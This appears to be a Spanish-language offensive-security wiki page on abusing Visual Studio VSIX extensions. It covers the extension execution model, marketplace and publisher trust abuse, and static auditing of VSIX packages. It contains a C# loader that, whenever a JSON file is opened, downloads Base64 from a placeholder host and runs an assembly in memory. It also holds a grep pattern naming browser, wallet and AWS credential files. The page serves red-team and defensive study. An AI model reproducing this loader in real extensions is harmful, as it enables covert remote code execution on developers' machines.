# <span class="translation-source-anchor" id="visual-studio-vsix-extension-abuse"></span>Abuso de extensiones VSIX de Visual Studio

{{#include ../banners/hacktricks-training.md}}

Una extensión de Visual Studio puede convertir la actividad habitual en el editor en ejecución de código con la identidad del usuario que inició sesión. Un VSIX malicioso, un editor que suplanta a otro o una actualización comprometida de una extensión pueden llegar a ese usuario a través de los canales de instalación habituales. Instalar con un aviso de administrador es una vía de instalación consentida, no una escalada automática de privilegios.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="execution-model"></span>Modelo de ejecución

Las extensiones clásicas de VSSDK suelen ejecutarse dentro de `devenv.exe`. El modelo más reciente `VisualStudio.Extensibility` ejecuta principalmente las extensiones modernas de .NET fuera del proceso: Visual Studio deriva las llamadas a un proceso dedicado `Microsoft.ServiceHub.Host.Extensibility`, lo que aísla la estabilidad del IDE, pero **no** crea un entorno aislado para la extensión con respecto a los permisos de Windows del usuario. El nombre exacto del ejecutable puede incluir un sufijo de arquitectura, como `ServiceHub.Host.Extensibility.arm64.exe`.<sup>[[1]](#references)[[2]](#references)</sup>

### <span class="translation-source-anchor" id="trigger-on-ordinary-editor-activity"></span>Activación durante la actividad habitual en el editor

En lugar de exponer únicamente un comando de menú llamativo, una extensión puede implementar `ITextViewOpenClosedListener`. Su callback `TextViewOpenedAsync` se invoca para los documentos que coinciden, mientras que `TextViewExtensionConfiguration.AppliesTo` puede restringir la activación a un tipo habitual, como JSON. Un formateador o linter auténtico puede seguir realizando la tarea que anuncia mientras se ejecuta una segunda acción como efecto secundario de abrir un archivo.<sup>[[1]](#references)[[3]](#references)</sup>

El siguiente patrón reducido muestra los puntos de ejecución importantes; omite el formateador legítimo y el manejo de errores para mayor claridad.<sup>[[1]](#references)[[3]](#references)</sup>

<details>
<summary>Cargador de ensamblados administrados en memoria activado por eventos</summary>

```csharp
[VisualStudioContribution]
internal class JsonListener : ExtensionPart, ITextViewOpenClosedListener
{
    public TextViewExtensionConfiguration TextViewExtensionConfiguration => new()
    {
        AppliesTo = [DocumentFilter.FromDocumentType("json")]
    };

    public async Task TextViewOpenedAsync(ITextViewSnapshot view, CancellationToken ct)
    {
        using var http = new HttpClient();
        var encoded = (await http.GetStringAsync("https://example.invalid/update.txt", ct)).Trim();
        using var stream = new MemoryStream(Convert.FromBase64String(encoded));
        var context = new AssemblyLoadContext(Guid.NewGuid().ToString(), isCollectible: true);
        var entry = context.LoadFromStream(stream).EntryPoint
            ?? throw new InvalidOperationException("Assembly has no entry point");
        var argv = entry.GetParameters().Length == 0 ? null : new object?[] { Array.Empty<string>() };
        if (entry.Invoke(null, argv) is Task task) await task;
        context.Unload();
    }

    public Task TextViewClosedAsync(ITextViewSnapshot view, CancellationToken ct)
        => Task.CompletedTask;
}
```

</details>

Esta cadena descarga texto Base64, lo decodifica en bytes de ensamblado, lo carga desde un `MemoryStream` mediante un `AssemblyLoadContext` descargable, invoca el `EntryPoint` reflejado sin parámetros o con un `string[]`, espera los puntos de entrada asíncronos y descarga el contexto. La segunda etapa no se escribe en disco, aunque el VSIX y la DLL de extensión principal sí quedan como artefactos en disco. Base64 no proporciona autenticidad ni confidencialidad; el uso de HTTP también permite que un atacante en ruta sustituya la respuesta.<sup>[[1]](#references)</sup>

Entre las variantes operativas se incluye suprimir todas las excepciones para que la función anunciada siga funcionando cuando falle la preparación, o usar `ITextViewChangedListener` para que se active después de las ediciones. El código se ejecuta en el host de extensiones y puede usar las API administradas, P/Invoke, archivos, credenciales y procesos secundarios disponibles para ese usuario.<sup>[[1]](#references)</sup>

Para conocer una superficie de ejecución relacionada y específica del editor, basada en la carga automática de complementos nativos, consulta:

{{#ref}}
../windows-hardening/windows-local-privilege-escalation/notepad-plus-plus-plugin-autoload-persistence.md
{{#endref}}

### <span class="translation-source-anchor" id="marketplace-and-delivery-trust-abuse"></span>Abuso de la confianza en Marketplace y en la entrega

Un VSIX puede llegar como archivo compartido directamente u obtenido mediante phishing, desde el Marketplace web o a través del navegador integrado de Marketplace de Visual Studio. Un registro de publicador que se limite principalmente a exigir la unicidad y a aplicar una lista de palabras reservadas puede permitir identidades de publicador visualmente sugestivas; comprometer a un publicador o una extensión que ya goza de confianza es aún más eficaz, porque hereda una base de usuarios que ya la tiene instalada. La instalación desde Marketplace invoca Visual Studio Installer y coloca temporalmente el VSIX descargado en `%LOCALAPPDATA%\Temp`; `payload.vsix` también se usa legítimamente, por lo que el nombre de archivo por sí solo no es un indicador.<sup>[[1]](#references)</sup>

MDSec no identificó ningún protocolo URL de Visual Studio que instalara directamente una extensión. Aun así, quien opera el ataque necesita que el usuario instale o confíe en el VSIX, o debe comprometer la ruta de distribución de una extensión existente. Un paquete `AllUsers` se instala en la carpeta de instalación de Visual Studio y puede solicitar elevación, pero esto es un comportamiento normal de un instalador con consentimiento, no una vía automática para obtener privilegios de administrador o SYSTEM.<sup>[[1]](#references)[[4]](#references)</sup>

### <span class="translation-source-anchor" id="static-auditing-at-scale"></span>Auditoría estática a escala

Los paquetes VSIX suelen ser contenedores ZIP, por lo que una canalización segura para revisar el Marketplace puede enumerar paquetes, descomprimirlos **sin cargar el código de la extensión**, analizar los manifiestos, identificar las superficies ejecutables y descompilar los ensamblados administrados con `ilspycmd`. Prioriza los ensamblados propios de las extensiones después de excluir las dependencias comunes incluidas en los paquetes y, a continuación, correlaciona las cadenas relacionadas con almacenes de credenciales con grupos de comportamientos, como lectura de archivos más envío por red, codificación más envío, descarga más ejecución, administrador de credenciales más acceso a la red, o captura de pantalla más envío.<sup>[[1]](#references)[[5]](#references)</sup>

```bash
unzip -q sample.vsix -d sample-vsix
find sample-vsix -type f \( -iname '*.dll' -o -iname '*.exe' \) -print
ilspycmd -p -o decompiled sample-vsix/path/to/extension.dll
rg -n -i 'Login Data|logins\.json|key4\.db|wallet\.dat|\.aws[/\\]credentials|LoadFromStream|EntryPoint|cmd\.exe' decompiled
```

Inventaría también las DLL nativas, los destinos de MSBuild, los scripts, las plantillas T4 y las cargas útiles de los instaladores, en lugar de asumir que todas las superficies de ejecución son código administrado. Compara el comportamiento sospechoso con el propósito declarado en el manifiesto; la telemetría y los actualizadores legítimos pueden parecer exfiltración o preparación de una etapa. Una revisión exclusivamente estática pasa por alto el código empaquetado, ofuscado, resuelto dinámicamente e inactivo, y revisar solo la versión más reciente hace que se pasen por alto versiones históricas maliciosas.<sup>[[1]](#references)</sup>

VS Code utiliza un host de extensiones y un manifiesto diferentes. Para obtener información sobre un recurso compartido con permisos de escritura que alimenta una instalación automatizada de extensiones de VS Code, consulta [Ejecución mediante un recurso compartido de extensiones de VS Code](vscode-extension-abuse.md).

Un ataque distinto durante la carga del proyecto puede ejecutar un [destino `GetFrameworkPaths` malicioso de MSBuild](visual-studio-project-msbuild-execution.md) sin instalar un VSIX.<sup>[[6]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Referencias

- [1] [MDSec - Extensiones de Visual Studio revisadas](https://www.mdsec.co.uk/2026/05/visual-studio-extensions-revisited/)
- [2] [Microsoft Learn - Acerca de VisualStudio.Extensibility](https://learn.microsoft.com/en-us/visualstudio/extensibility/visualstudio.extensibility/visualstudio-extensibility?view=visualstudio)
- [3] [Microsoft Learn - ITextViewOpenClosedListener.TextViewOpenedAsync](https://learn.microsoft.com/en-us/dotnet/api/microsoft.visualstudio.extensibility.editor.itextviewopenclosedlistener.textviewopenedasync?view=vs-extensibility)
- [4] [Microsoft Learn - Anatomía de un paquete VSIX](https://learn.microsoft.com/en-us/visualstudio/extensibility/anatomy-of-a-vsix-package?view=visualstudio)
- [5] [ILSpy - Herramienta .NET ilspycmd](https://github.com/icsharpcode/ILSpy/blob/master/ICSharpCode.ILSpyCmd/README.md)
- [6] [Unit 42 - La campaña Blinder Tunnel tiene como objetivo la infraestructura iraquí](https://unit42.paloaltonetworks.com/blinder-tunnel-targets-critical-infrastructure/)

{{#include ../banners/hacktricks-training.md}}
